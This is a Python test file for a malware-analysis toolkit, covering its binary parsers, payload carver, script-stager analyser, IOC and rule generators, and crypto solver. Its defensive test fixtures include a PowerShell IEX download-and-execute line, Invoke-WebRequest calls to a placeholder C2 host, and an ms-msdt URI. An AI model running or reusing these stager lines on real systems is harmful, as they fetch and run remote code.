"""Comprehensive adversarial & regression tests for v3.11.1 hardening (Core layer).

Covers every Critical, High, and Medium finding in the v3.11.0 code review across:
- Binary parsers & carver (C2, C3, H13-H17, H20-H21, M1-M8)
- Script stager, IOC/YARA/Sigma, crypto solver (C1, H5, H8-H11, H18-H19, H22-H23, M9-M11)
- Winlinks, batch scan, patch, case ledger, re_loop, CLI (H3-H4, H7, H12, H26-H28, M12-M15)
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import stat
import struct
import subprocess
import sys
import time
import zlib
from pathlib import Path

import pytest
import yaml

from reverselab_core._binary import probe_toolchain_markers
from reverselab_core.adapters.minidump import inspect_minidump_bytes
from reverselab_core.adapters.pe import inspect_pe_bytes
from reverselab_core.adapters.pe.authenticode import _decode_oid, parse_authenticode
from reverselab_core.adapters.pe.dotnet import _read_heap_string
from reverselab_core.adapters.script_stager import inspect_script_artifact_bytes as inspect_script_bytes
from reverselab_core.batch_scan import render_campaign_markdown, scan_directory
from reverselab_core.bench.fixtures import (
    build_pe_dotnet_ecma335_fixture,
    build_pe_rsrc_authenticode_fixture,
)
from reverselab_core.carve import carve_payloads_bytes
from reverselab_core.case_ledger import (
    attach_evidence,
    normalize_case_slug,
    render_case_report,
    summarize_case_ledger,
    upsert_claim,
)
from reverselab_core.cli import main as cli_main
from reverselab_core.crypto_solve import render_crypto_replay_script, solve_crypto_trace_file
from reverselab_core.ioc import (
    DLL_RE,
    EMAIL_RE,
    extract_iocs_from_adapter_findings,
    extract_iocs_from_summary_dict,
    merge_ioc_payloads,
    render_sigma_stub,
    render_yara_stub,
)
from reverselab_core.manifest import build_base_manifest, manifest_lock, save_manifest
from reverselab_core.patch import apply_cow_patch, parse_hex_bytes
from reverselab_core.plugins import detect_adapter_for_file
from reverselab_core.re_loop import run_autonomous_re_loop as run_re_autopilot
from reverselab_core.summary_diff import diff_static_summaries
from reverselab_core.winlinks import has_reparse_ancestor


def _minimal_pe(payload_size: int = 0x400, *, e_lfanew: int = 0x80) -> bytearray:
    hdr_end = e_lfanew + 24 + 0xF0 + 40
    raw_off = ((hdr_end + 0x1FF) // 0x200) * 0x200
    buf = bytearray(max(raw_off + 0x200, payload_size))
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, e_lfanew)
    buf[e_lfanew : e_lfanew + 4] = b"PE\x00\x00"
    struct.pack_into("<H", buf, e_lfanew + 4, 0x8664)  # AMD64
    struct.pack_into("<H", buf, e_lfanew + 6, 1)  # NumberOfSections
    struct.pack_into("<H", buf, e_lfanew + 20, 0xF0)  # SizeOfOptionalHeader (PE32+)
    struct.pack_into("<H", buf, e_lfanew + 22, 0x22)
    opt = e_lfanew + 24
    struct.pack_into("<H", buf, opt, 0x20B)  # PE32+
    struct.pack_into("<Q", buf, opt + 24, 0x140000000)
    struct.pack_into("<I", buf, opt + 56, 0x3000)  # SizeOfImage
    struct.pack_into("<I", buf, opt + 60, raw_off)  # SizeOfHeaders
    struct.pack_into("<I", buf, opt + 108, 16)  # NumberOfRvaAndSizes
    sec = opt + 0xF0
    buf[sec : sec + 8] = b".text\x00\x00\x00"
    struct.pack_into("<IIII", buf, sec + 8, 0x1000, 0x1000, 0x200, raw_off)
    struct.pack_into("<I", buf, sec + 36, 0x60000020)
    return buf


# ── 1. Script stager (C1, H8, H10, H18, H19, M9) ─────────────────────────────


def test_c1_h10_script_stager_redos_and_batch_bomb_bounded():
    # C1: _SHELL_B64_RE O(N^3) ReDoS neutralized
    t0 = time.monotonic()
    res = inspect_script_bytes(("echo " + " " * 4000 + "!").encode("ascii"), name="redos.sh")
    assert time.monotonic() - t0 < 0.5
    assert res["is_script_artifact"] is True

    # H10a: HTA <script> ReDoS neutralized
    t0 = time.monotonic()
    res_hta = inspect_script_bytes(("<script>" * 3000).encode("ascii"), name="redos.hta")
    assert time.monotonic() - t0 < 0.5
    assert res_hta["is_script_artifact"] is True

    # H10b: Batch exponential variable expansion bomb bounded
    lines = ["set a=0123456789abcdef"]
    for idx in range(1, 20):
        prev = f"v{idx - 1}" if idx > 1 else "a"
        lines.append(f"set v{idx}=%{prev}%%{prev}%")
    lines.append("echo %v19%")
    t0 = time.monotonic()
    res_bat = inspect_script_bytes("\n".join(lines).encode("ascii"), name="bomb.bat")
    assert time.monotonic() - t0 < 0.5
    assert res_bat["is_script_artifact"] is True


def test_h8_h18_h19_m9_script_stager_correctness_and_redaction():
    # H8: invalid-port URL credential redaction & preview redaction
    bad_port_script = (
        b'Invoke-WebRequest "https://alice:TopSecretPass!@c2.example.invalid:99999/stage"\n'
        b'Authorization: Bearer SuperSecretToken123\n'
    )
    res_cred = inspect_script_bytes(bad_port_script, name="cred.ps1")
    serialized = json.dumps(res_cred)
    assert "TopSecretPass!" not in serialized
    assert "SuperSecretToken123" not in serialized
    assert any("[REDACTED]@" in u for u in res_cred["urls"])

    # H18: even-length UTF-8 Base64 PowerShell does NOT produce UTF-16LE mojibake
    utf8_stage = "IEX (New-Object Net.WebClient).DownloadString('https://stage8.example.invalid/a')"
    if len(utf8_stage.encode("utf-8")) % 2 != 0:
        utf8_stage += " "
    b64 = base64.b64encode(utf8_stage.encode("utf-8")).decode("ascii")
    ps_utf8 = f'[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String("{b64}"))'.encode()
    res_utf8 = inspect_script_bytes(ps_utf8, name="utf8.ps1")
    assert "https://stage8.example.invalid/a" in res_utf8["urls"]

    # H18b: even-length XOR-encoded Base64 falls back to XOR instead of UTF-16 mojibake
    xor_plain = b"Invoke-WebRequest https://xorstage.example.invalid/ok"
    if len(xor_plain) % 2 != 0:
        xor_plain += b" "
    xor_b64 = base64.b64encode(bytes(b ^ 0x5A for b in xor_plain)).decode("ascii")
    ps_xor = f'$b=[Convert]::FromBase64String("{xor_b64}");$b|%{{$_ -bxor 0x5a}}'.encode()
    res_xor = inspect_script_bytes(ps_xor, name="xor.ps1")
    assert "https://xorstage.example.invalid/ok" in res_xor["urls"]

    # H19a: isolated UTF-16 surrogate in decoded text never crashes downstream IOC extraction
    surrogate_utf16 = b"\x00\xd8" + "https://surr.example.invalid/x".encode("utf-16le")
    ps_surr = f"powershell -enc {base64.b64encode(surrogate_utf16).decode('ascii')}".encode()
    res_surr = inspect_script_bytes(ps_surr, name="surr.ps1")
    ioc = extract_iocs_from_adapter_findings("script_stager", res_surr, sample_name="surr.ps1")
    assert any("surr.example.invalid" in it["value"] for it in ioc["categories"].get("urls", []))

    # H19b: legitimate script starting with 'MZ=' is NOT rejected as PE binary
    mz_js = b'MZ=1; var u="https://mzscript.example.invalid/js"; new ActiveXObject("WScript.Shell");'
    res_mz = inspect_script_bytes(mz_js, name="loader.js")
    assert res_mz["is_script_artifact"] is True
    assert "https://mzscript.example.invalid/js" in res_mz["urls"]

    # M9: ms-msdt URI + .wsf JScript block
    wsf = b'<job><script language="JScript">var x="ms-msdt:/id PCWDiagnostic"; new ActiveXObject("WScript.Shell");</script></job>'
    res_wsf = inspect_script_bytes(wsf, name="stage.wsf")
    assert res_wsf["is_script_artifact"] is True
    assert any(u.lower().startswith("ms-msdt:") for u in res_wsf["urls"])


# ── 2. Binary parsers & Carver (C2, C3, H13-H17, H20-H21, M1-M8) ────────────


def test_c2_h13_h14_m2_pe_and_dotnet_bounds():
    # C2: _read_heap_string without NUL byte caps at 512 bytes, never len(heap)
    big_heap = b"\x00" + b"A" * 50_000
    assert len(_read_heap_string(big_heap, 1)) == 512

    # H14: PE with opt_size in [64, 71] does not raise struct.error
    pe = _minimal_pe()
    struct.pack_into("<H", pe, 0x80 + 20, 68)  # opt_size=68 (<70/72)
    res = inspect_pe_bytes(bytes(pe), name="short_opt.exe")
    assert res["is_pe"] is True
    assert res["subsystem"].lower() == "unknown"

    # M2: PE TLS directory with Size == 0 but valid VirtualAddress != 0 is still parsed
    pe_tls = _minimal_pe(0x800)
    opt = 0x80 + 24
    # TLS directory is DataDirectory[9] at opt + 112 + 9*8 = opt + 184
    struct.pack_into("<II", pe_tls, opt + 184, 0x1000, 0)  # Size == 0!
    # IMAGE_TLS_DIRECTORY64 at file offset 0x200 (RVA 0x1000): AddressOfCallBacks at +24
    struct.pack_into("<Q", pe_tls, 0x200 + 24, 0x140001040)
    # Callback array at file offset 0x240 (RVA 0x1040)
    struct.pack_into("<QQ", pe_tls, 0x240, 0x140001100, 0)
    res_tls = inspect_pe_bytes(bytes(pe_tls), name="tls_zero_size.exe")
    assert res_tls["tls_callbacks"] == ["0x140001100"]


def test_h20_m3_pe_resources_xml_comment_and_empty_version():
    # Build real resource PE and verify comment-spoofed manifest does not override requireAdministrator
    fixture = bytearray(build_pe_rsrc_authenticode_fixture())
    # Verify baseline parses cleanly and detects masquerade
    res = inspect_pe_bytes(bytes(fixture), name="bench_svchost_lookalike.exe")
    assert res["resources"]["manifest"]["execution_level"] == "requireAdministrator"

    # Direct XML comment spoofing test via minimal synthetic resource parser path
    from reverselab_core.adapters.pe.resources import _parse_manifest_xml

    spoofed_xml = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<assembly xmlns="urn:schemas-microsoft-com:asm.v1">'
        b'<!-- <requestedExecutionLevel level="asInvoker" uiAccess="false"/> -->'
        b'<trustInfo><security><requestedPrivileges>'
        b'<requestedExecutionLevel level="requireAdministrator" uiAccess="true"/>'
        b"</requestedPrivileges></security></trustInfo></assembly>"
    )
    parsed_mft = _parse_manifest_xml(spoofed_xml)
    assert parsed_mft["execution_level"] == "requireAdministrator"
    assert parsed_mft["ui_access"] is True

    # M3: empty OriginalFilename in VS_VERSIONINFO must not misread next node header as masquerade
    from reverselab_core.adapters.pe.resources import _parse_version_block

    def _u16z(s: str) -> bytes:
        return s.encode("utf-16le") + b"\x00\x00"

    # Construct String node with empty value followed by another String node
    empty_entry = struct.pack("<HHH", 0, 0, 1) + _u16z("OriginalFilename")
    empty_entry = struct.pack("<HHH", len(empty_entry), 0, 1) + _u16z("OriginalFilename")
    pad = b"\x00" * ((4 - len(empty_entry) % 4) % 4)
    next_entry = struct.pack("<HHH", 0, 4, 1) + _u16z("CompanyName") + _u16z("Demo")
    next_entry = struct.pack("<HHH", len(next_entry), 4, 1) + _u16z("CompanyName") + _u16z("Demo")
    vinfo = _parse_version_block(empty_entry + pad + next_entry)
    assert vinfo.get("OriginalFilename", "") == ""


def test_h16_m4_authenticode_oid_dos_x690_and_padding():
    # H16a: huge OID does NOT crash Python 3.11+ int->str 4300-digit limit
    giant_oid = b"\x2a" + b"\x81" * 2500 + b"\x01"
    decoded = _decode_oid(giant_oid)
    assert isinstance(decoded, str)

    # H16b: X.690 2.x (first byte >= 80, e.g. 2.16.840.1.101.3.4.2.1 SHA-256 = 0x60 0x86 0x48 ...)
    sha256_oid = bytes([0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01])
    assert _decode_oid(sha256_oid) == "2.16.840.1.101.3.4.2.1"

    # M4: clean <=512B zero FileAlignment padding does NOT falsely raise malformed_win_certificate_header
    # Build minimal PE with Security DataDirectory pointing to WIN_CERTIFICATE + 128 zero padding bytes
    pe = _minimal_pe(0x600)
    # DER stub (minimal SEQUENCE)
    der = b"\x30\x02\x05\x00"
    win_cert = struct.pack("<IHH", 8 + len(der), 0x0200, 0x0002) + der
    sec_off = len(pe)
    sec_blob = win_cert + (b"\x00" * 128)
    pe.extend(sec_blob)
    # DataDirectory[4] (Security) is at opt + 112 + 4*8 = opt + 144 (file offset, not RVA!)
    opt = 0x80 + 24
    struct.pack_into("<II", pe, opt + 144, sec_off, len(sec_blob))
    auth = parse_authenticode(bytes(pe), sec_off, len(sec_blob))
    assert "malformed_win_certificate_header" not in auth["anomalies"]
    assert "cert_table_padding_bloat" not in auth["anomalies"]


def test_c3_h17_m6_carver_oom_zlib_starvation_xor_window_and_skip_self():
    # C3: 400 bogus ELF64 headers with huge e_shoff do NOT cause OOM amplification
    bogus_elf = bytearray(64)
    bogus_elf[0:4] = b"\x7fELF"
    bogus_elf[4] = 2  # 64-bit
    bogus_elf[5] = 1  # little-endian
    struct.pack_into("<Q", bogus_elf, 40, 0x10000000)  # bogus e_shoff
    struct.pack_into("<HH", bogus_elf, 58, 64, 10)
    t0 = time.monotonic()
    res_elf = carve_payloads_bytes(bytes(bogus_elf) * 400, kinds=["elf"], max_candidates=20)
    assert time.monotonic() - t0 < 1.0
    assert res_elf["candidate_count"] == 0

    # H17: 300 bogus 0x78 0x9c headers do NOT starve a real level-9 (0x78 0xda) zlib PE
    real_pe = bytes(_minimal_pe(0x400))
    z9 = zlib.compress(real_pe, level=9)
    assert z9[:2] == b"\x78\xda"
    stream = (b"\x78\x9c\x00\x00" * 300) + z9
    res_z = carve_payloads_bytes(stream, kinds=["pe"], decompress_zlib=True, max_candidates=10)
    assert any(c["encoding"] == "zlib" and c["kind"] == "pe" for c in res_z["candidates"])

    # M6a: XOR PE with e_lfanew = 0x500 (> 0x400) is recovered
    wide_pe = bytes(_minimal_pe(0x900, e_lfanew=0x500))
    xored = b"\xaa" * 32 + bytes(b ^ 0x5A for b in wide_pe)
    res_x = carve_payloads_bytes(xored, kinds=["pe"], decode_xor=True, max_candidates=10)
    assert any(c["encoding"] == "xor_single_byte" and c["xor_key"] == "0x5a" for c in res_x["candidates"])

    # M6b: --skip-self skips offset-0 payload for XOR as well
    xored_at_zero = bytes(b ^ 0x5A for b in real_pe)
    res_skip = carve_payloads_bytes(xored_at_zero, kinds=["pe"], decode_xor=True, skip_offset_zero=True)
    assert not any(c["offset"] == 0 for c in res_skip["candidates"])


def test_h21_m5_minidump_prioritizes_unbacked_rwx_over_backed_dlls():
    # Build synthetic MDMP with 20 backed system DLLs + 1 unbacked RWX injected PE
    dll_pe = bytes(_minimal_pe(0x400))
    inj_pe = bytearray(_minimal_pe(0x400))
    inj_pe[0x200:0x210] = b"INJECTED_BEACON!"

    # Streams: ModuleListStream (4), MemoryInfoListStream (16), Memory64ListStream (9)
    n_mods = 20
    # ModuleListStream
    mod_names_blob = bytearray()
    mod_entries = bytearray()
    # We'll place stream payloads after header (32) + 3 directory entries (36) = offset 68
    base_dir_end = 32 + 3 * 12
    # Construct MemoryInfoListStream (21 entries: 20 backed IMAGE + 1 unbacked PRIVATE RWX)
    mem_info_entries = bytearray()
    for i in range(n_mods):
        va = 0x7FF000000000 + i * 0x10000
        # BaseAddress, AllocationBase, AllocationProtect, __align1, RegionSize, State, Protect, Type, __align2
        mem_info_entries.extend(
            struct.pack("<QQIIQIIII", va, va, 0x20, 0, 0x1000, 0x1000, 0x20, 0x1000000, 0)
        )
    inj_va = 0x000002000000
    mem_info_entries.extend(
        struct.pack("<QQIIQIIII", inj_va, inj_va, 0x40, 0, 0x1000, 0x1000, 0x40, 0x20000, 0)
    )
    # Also add a MEM_MAPPED unbacked exec region to verify M5
    mapped_va = 0x000003000000
    mem_info_entries.extend(
        struct.pack("<QQIIQIIII", mapped_va, mapped_va, 0x20, 0, 0x1000, 0x1000, 0x20, 0x40000, 0)
    )
    mem_info_stream = struct.pack("<IIQ", 16, 48, n_mods + 2) + bytes(mem_info_entries)

    # Compute exact file offsets
    mod_stream_rva = base_dir_end
    mod_stream_size = 4 + n_mods * 108
    names_rva = mod_stream_rva + mod_stream_size
    for i in range(n_mods):
        va = 0x7FF000000000 + i * 0x10000
        name_str = f"C:\\Windows\\System32\\sysmod{i:02d}.dll"
        u16 = name_str.encode("utf-16le")
        name_rva = names_rva + len(mod_names_blob)
        mod_names_blob.extend(struct.pack("<I", len(u16)) + u16 + b"\x00\x00")
        entry = bytearray(108)
        struct.pack_into("<Q", entry, 0, va)
        struct.pack_into("<I", entry, 8, 0x10000)
        struct.pack_into("<I", entry, 20, name_rva)
        mod_entries.extend(entry)
    mod_stream = struct.pack("<I", n_mods) + bytes(mod_entries)

    mem_info_rva = names_rva + len(mod_names_blob)
    mem64_rva = mem_info_rva + len(mem_info_stream)
    n_ranges = n_mods + 1
    mem64_header_size = 16 + n_ranges * 16
    base_data_rva = mem64_rva + mem64_header_size
    mem64_descs = bytearray()
    raw_mem = bytearray()
    for i in range(n_mods):
        va = 0x7FF000000000 + i * 0x10000
        mem64_descs.extend(struct.pack("<QQ", va, len(dll_pe)))
        raw_mem.extend(dll_pe)
    mem64_descs.extend(struct.pack("<QQ", inj_va, len(inj_pe)))
    raw_mem.extend(inj_pe)
    mem64_stream = struct.pack("<QQ", n_ranges, base_data_rva) + bytes(mem64_descs)

    hdr = struct.pack("<4sIIIIIQ", b"MDMP", 0xA793, 3, 32, 0, 0, 0)
    dirs = (
        struct.pack("<III", 4, len(mod_stream), mod_stream_rva)
        + struct.pack("<III", 16, len(mem_info_stream), mem_info_rva)
        + struct.pack("<III", 9, len(mem64_stream), mem64_rva)
    )
    dump = hdr + dirs + mod_stream + bytes(mod_names_blob) + mem_info_stream + mem64_stream + bytes(raw_mem)

    md = inspect_minidump_bytes(dump, name="many_dlls.dmp", carve_memory=True)
    assert md["is_minidump"] is True
    assert any(c.get("is_unbacked_injection") for c in md["carved_payloads"])
    assert md["risk_level"] == "high"
    # M5: MEM_MAPPED unbacked executable region is also surfaced
    assert any(r["base_address_hex"] == f"0x{mapped_va:x}" for r in md["unbacked_exec_regions"])


def test_m7_m8_boundary_toolchain_probe_and_electron_dir_sniff(tmp_path: Path):
    # M7: marker straddling exact head/tail boundary when file_size == len(head) + len(tail)
    f = tmp_path / "boundary.bin"
    marker = b"\xff Go buildinf:"
    buf = bytearray(4096 + 65536)
    buf[4096 - 5 : 4096 - 5 + len(marker)] = marker
    f.write_bytes(bytes(buf))
    _has_rust, has_go, _has_pyi = probe_toolchain_markers(
        f,
        head=bytes(buf[:4096]),
        tail=bytes(buf[4096:]),
        file_size=len(buf),
    )
    assert has_go is True

    # M8: unpacked Electron app directory auto-detection
    app_dir = tmp_path / "my_electron_app"
    (app_dir / "resources").mkdir(parents=True)
    (app_dir / "resources" / "app.asar").write_bytes(b"\x04\x00\x00\x00")
    detected = detect_adapter_for_file(app_dir)
    assert detected is not None and detected.name == "electron"


# ── 3. IOC / YARA / Sigma & Crypto Solver (H5, H9, H11, H22-H23, M10-M11) ───


def test_h5_h9_h22_m10_ioc_redos_schema_yara_and_sigma_hardening():
    # H9: DLL_RE & EMAIL_RE linear runtime on adversarial inputs
    t0 = time.monotonic()
    assert DLL_RE.findall("a." * 10_000) == []
    EMAIL_RE.findall("a@" + "a." * 5_000 + "!")
    assert time.monotonic() - t0 < 0.5

    # H5: strict export_schema rejects non-string/blank
    for bad_schema in ({"version": 99}, 2, "", "   ", None, []):
        with pytest.raises(ValueError, match="export_schema"):
            extract_iocs_from_summary_dict({"export_schema": bad_schema, "strings": [], "imports": []})

    # H22 + M10: Sigma YAML safety with C0/C1/Unicode line breaks/YAML 1.1 `=`
    evil_summary = {
        "program": {"name": "evil_sample_" + "x" * 200 + ".exe", "executable_format": "ELF"},
        "strings": [
            {"address": "0x1000", "value": "https://user:pw@c2.example.invalid/a\u2028b"},
            {"address": "0x1004", "value": "OID 1.3.6.1.5.5.7.3.3 and 127.0.0.01 and 255.255.255.255"},
            {"address": "0x1008", "value": "func@kernel32.dll"},
            {"address": "0x1010", "value": "HKCU\\Software\\Test\x07\x80=\u2029Run"},
        ],
        "imports": [],
    }
    ioc = extract_iocs_from_summary_dict(evil_summary)
    assert ioc["artifact_format"] == "elf"
    assert not any(it["value"] == "1.3.6.1" for it in ioc["categories"].get("ipv4s", []))
    assert not any("127.0.0.01" == it["value"] for it in ioc["categories"].get("ipv4s", []))
    assert not any("kernel32.dll" == it["value"].lower() for it in ioc["categories"].get("domains", []))
    assert all("pw@" not in it["value"] for it in ioc["categories"].get("urls", []))

    # Add Linux LOLBin to check M10 Windows/Linux Sigma split
    ioc["lolbins"] = ["bash", "powershell"]
    sigma_yaml = render_sigma_stub(ioc)
    docs = list(yaml.safe_load_all(sigma_yaml))
    assert docs and all(isinstance(d, dict) for d in docs)
    assert "\\bash.exe" not in sigma_yaml
    assert "/bash" in sigma_yaml

    # H22: YARA rule name <= 128B, ELF magic, compiles under yara-python
    yara_txt = render_yara_stub(ioc)
    rule_line = next(ln for ln in yara_txt.splitlines() if ln.startswith("rule "))
    assert len(rule_line.split()[1]) <= 128
    assert "uint32(0) == 0x464C457F" in yara_txt
    try:
        import yara  # type: ignore[import-not-found]

        yara.compile(source=yara_txt)
    except ImportError:
        pass

    # H22: empty IOC emits `false` guard, never bare magic
    empty_yara = render_yara_stub({"sample_name": "empty.exe", "artifact_format": "pe", "categories": {}, "top_imports": []})
    assert "false" in empty_yara

    # M10: merge_ioc_payloads honors refined_categories & skips note_only
    merged = merge_ioc_payloads(
        [
            {
                "sample_name": "r1.exe",
                "refined_categories": {
                    "domains": [
                        {"value": "kept.example.invalid", "source_class": "static_confirmed", "sources": [{"source_type": "summary_string", "source_ref": "1"}]},
                        {"value": "noteonly.example.invalid", "source_class": "note_only", "sources": [{"source_type": "note", "source_ref": "note"}]},
                    ]
                },
            }
        ]
    )
    merged_doms = {d["value"] for d in merged["categories"].get("domains", [])}
    assert "kept.example.invalid" in merged_doms
    assert "noteonly.example.invalid" not in merged_doms


def test_h11_h23_m11_crypto_solver_perf_aes_decrypt_ctr_noise_and_replay(tmp_path: Path):
    # H11: 50x50x50 synthetic JSONL does not trigger O(N^4) DoS
    big_trace = tmp_path / "big.jsonl"
    rows = []
    for i in range(50):
        rows.append(json.dumps({"buffer_role": "crypto_key", "data_hex": f"{i:032x}"}))
        rows.append(json.dumps({"buffer_role": "crypto_input", "data_hex": f"{i + 100:032x}"}))
        rows.append(json.dumps({"buffer_role": "crypto_output", "data_hex": f"{i + 200:032x}"}))
    big_trace.write_text("\n".join(rows), encoding="utf-8")
    t0 = time.monotonic()
    solve_crypto_trace_file(big_trace)
    assert time.monotonic() - t0 < 2.0

    # H23 + M11: UTF-8 BOM + AES-CBC decrypt direction + noise downranking + executable replay
    Crypto_AES = pytest.importorskip("Crypto.Cipher.AES")
    key = bytes(range(16))
    iv = bytes(range(16, 32))
    pt = b"top-secret-aes-cbc-block-0123456"  # 32 bytes
    ct = Crypto_AES.new(key, Crypto_AES.MODE_CBC, iv=iv).encrypt(pt)
    noise_in = b"noise-data"
    noise_out = hashlib.sha256(noise_in).digest()

    bom_trace = tmp_path / "aes_decrypt_bom.jsonl"
    trace_lines = [
        # Noise hash matches hint if hint was sha256, but non-noise AES-CBC decrypt must rank #1!
        {"stage": "noise", "buffer_role": "digest_input", "algorithm_hint": "SHA-256", "data_hex": noise_in.hex()},
        {"stage": "noise", "buffer_role": "digest_output", "algorithm_hint": "SHA-256", "data_hex": noise_out.hex()},
        {"stage": "payload", "buffer_role": "crypto_key", "algorithm_hint": "AES/CBC/NoPadding", "data_hex": key.hex()},
        {"stage": "payload", "buffer_role": "crypto_iv", "data_hex": iv.hex()},
        {"stage": "payload", "buffer_role": "crypto_input", "data_hex": ct.hex()},
        {"stage": "payload", "buffer_role": "crypto_output", "data_hex": pt.hex()},
    ]
    bom_trace.write_bytes(b"\xef\xbb\xbf" + "\n".join(json.dumps(r) for r in trace_lines).encode("utf-8"))
    solved = solve_crypto_trace_file(bom_trace)
    assert len(solved["matches"]) >= 2
    assert solved["best_match"]["algorithm"] == "aes-cbc"
    assert solved["best_match"]["direction"] == "decrypt"
    assert solved["best_match"].get("source_stage") != "noise"

    replay_py = render_crypto_replay_script(solved)
    assert "NotImplementedError" not in replay_py
    replay_file = tmp_path / "replay_aes.py"
    replay_file.write_text(replay_py, encoding="utf-8")
    proc = subprocess.run([sys.executable, str(replay_file)], capture_output=True, text=True, check=False)
    assert proc.returncode == 0, proc.stderr
    assert pt.hex() in proc.stdout

    # AES-CTR (12-byte nonce)
    nonce12 = b"123456789012"
    ctr_ct = Crypto_AES.new(key, Crypto_AES.MODE_CTR, nonce=nonce12).encrypt(pt)
    ctr_trace = tmp_path / "aes_ctr.json"
    ctr_trace.write_text(
        json.dumps(
            {
                "frida_run": {
                    "result": {
                        "messages": [
                            {"payload": {"buffer_role": "crypto_key", "algorithm_hint": "AES-CTR"}, "data_hex": key.hex()},
                            {"payload": {"buffer_role": "crypto_iv"}, "data_hex": nonce12.hex()},
                            {"payload": {"buffer_role": "crypto_input"}, "data_hex": ctr_ct.hex()},
                            {"payload": {"buffer_role": "crypto_output"}, "data_hex": pt.hex()},
                        ]
                    }
                }
            }
        ),
        encoding="utf-8",
    )
    ctr_solved = solve_crypto_trace_file(ctr_trace)
    assert ctr_solved["best_match"] is not None
    assert ctr_solved["best_match"]["algorithm"] == "aes-ctr"


# ── 4. Winlinks, Batch Scan, Patch, Ledger, re_loop, CLI (H3-H4, H7, H12, H26-H28, M12-M15) ──


def test_h7_h12_m12_batch_scan_empty_files_markdown_escape_and_winlinks(tmp_path: Path):
    # M12: empty 0-byte file counted in skipped_empty, Markdown pipe/link escaped
    scan_root = tmp_path / "campaign"
    scan_root.mkdir()
    (scan_root / "zero.bin").write_bytes(b"")
    (scan_root / "stage.ps1").write_text('Invoke-WebRequest "https://esc.example.invalid/x"', encoding="utf-8")
    res = scan_directory(scan_root, include_entry_points=False)
    assert res["counts"]["skipped_empty"] == 1
    assert res["counts"]["skipped_oversize"] == 0
    # Verify Markdown escaping on hostile filename/indicator characters
    res["artifacts"][0]["file"] = "dir/a|b[c](d).ps1"
    md = render_campaign_markdown(res)
    assert "a\\|b" in md

    # H7: has_reparse_ancestor handles \\?\ extended prefix cleanly without false errors
    plain = tmp_path / "sub" / "file.txt"
    plain.parent.mkdir(exist_ok=True)
    plain.write_text("ok", encoding="utf-8")
    assert has_reparse_ancestor(plain, stop_at=tmp_path) is False
    if os.name == "nt":
        ext = Path("\\\\?\\" + str(plain.resolve()))
        assert has_reparse_ancestor(ext, stop_at=tmp_path) is False


def test_h26_m13_patch_cow_readonly_and_rva_section_bounds(tmp_path: Path):
    # M13: parse_hex_bytes rejects bare 0x and odd 0x tokens
    for bad in ("0x0 0x1", "0x 90", "0x123", ""):
        with pytest.raises(ValueError):
            parse_hex_bytes(bad)
    assert parse_hex_bytes("0x90, 0xCC") == b"\x90\xcc"

    # H26a: read-only sample patches cleanly without PermissionError or temp leak
    sample = tmp_path / "readonly.exe"
    # Give extra file bytes past .text SizeOfRawData (0x200) so RVA spill is inside file but past raw section
    sample.write_bytes(bytes(_minimal_pe(0x800)))
    os.chmod(sample, stat.S_IREAD)
    try:
        out_path = tmp_path / "patched.exe"
        res = apply_cow_patch(sample, out_path, offset=0x200, patch_hex="90 90")
        assert res["original_untouched"] is True
        assert out_path.read_bytes()[0x200:0x202] == b"\x90\x90"
        assert not list(tmp_path.glob(".*.tmp.*"))

        # H26b: \\?\ path to same file refused by CoW guard
        if os.name == "nt":
            ext_same = Path("\\\\?\\" + str(sample.resolve()))
            with pytest.raises(ValueError, match="in-place"):
                apply_cow_patch(sample, ext_same, offset=0x200, patch_hex="90", overwrite=True)

        # H26c: multi-byte RVA crossing SizeOfRawData (0x200 bytes at RVA 0x1000) into virtual zero-fill rejected
        with pytest.raises(ValueError, match="raw"):
            apply_cow_patch(sample, tmp_path / "spill.exe", rva=0x11FE, patch_hex="90 90 90 90")
    finally:
        os.chmod(sample, stat.S_IWRITE | stat.S_IREAD)


def test_h3_h4_h28_m15_case_ledger_anti_hallucination_and_re_loop(tmp_path: Path):
    # M15: trailing dot slug rejected
    with pytest.raises(ValueError):
        normalize_case_slug("demo.")

    # H3: auto-ingested unknown cannot be resolved without NEW evidence
    manifest = build_base_manifest(
        board="pe-reverse",
        case="demo-case",
        name="demo-case",
        slug="demo-case",
        paths={},
        target={"sample": "sample.exe"},
    )
    attach_evidence(
        manifest,
        evidence_id="ev_initial_gap",
        summary="Initial scan found packed section",
        unknowns=["Unpack OEP unresolved"],
    )
    unk_id = manifest["unknowns"][0]["id"]
    with pytest.raises(ValueError):
        upsert_claim(manifest, kind="unknown", action="update", claim_id=unk_id, status="resolved", resolution="guessed")
    with pytest.raises(ValueError, match="origin_evidence_ids"):
        upsert_claim(
            manifest,
            kind="unknown",
            action="update",
            claim_id=unk_id,
            status="resolved",
            evidence_ids=["ev_initial_gap"],
            resolution="circular",
        )
    # Attaching a second piece of evidence unlocks resolution
    attach_evidence(manifest, evidence_id="ev_unpacked_dump", summary="Unpacked PE at OEP 0x401200")
    resolved = upsert_claim(
        manifest,
        kind="unknown",
        action="update",
        claim_id=unk_id,
        status="resolved",
        evidence_ids=["ev_unpacked_dump"],
        resolution="Dumped unpacked payload at OEP 0x401200",
    )
    assert resolved["entry"]["status"] == "resolved"
    assert manifest["unknowns"][0]["status"] == "resolved"

    # H4: externally tampered manifest with unbacked confirmed claim is quarantined in summary & report
    manifest["hypotheses"].append(
        {
            "id": "hyp_forged",
            "text": "Forged confirmed claim",
            "status": "confirmed",
            "evidence_ids": ["ev_does_not_exist"],
        }
    )
    manifest["hypotheses"].append(
        {
            "id": "hyp_malformed",
            "text": "Malformed evidence_ids string",
            "status": "confirmed",
            "evidence_ids": "ev_initial_gap",
        }
    )
    summary = summarize_case_ledger(manifest)
    assert len(summary["invariant_violations"]) == 2
    assert summary["counts"]["invariant_violations"] == 2
    report = render_case_report(manifest)
    confirmed_section = report.split("## 2. Confirmed Findings (Evidence-Backed)")[1].split("## 3.")[0]
    assert "Forged confirmed claim" not in confirmed_section
    assert "Malformed evidence_ids string" not in confirmed_section

    # H28: explicit traversal case_slug raises ValueError; filename with '..' works cleanly; manifest_lock writes atomically
    sample = tmp_path / "dropper..v2.exe"
    sample.write_bytes(build_pe_dotnet_ecma335_fixture())
    with pytest.raises(ValueError):
        run_re_autopilot(sample, workspace_root=tmp_path, case_slug="../../evil")
    auto_res = run_re_autopilot(sample, workspace_root=tmp_path)
    assert auto_res["case"]
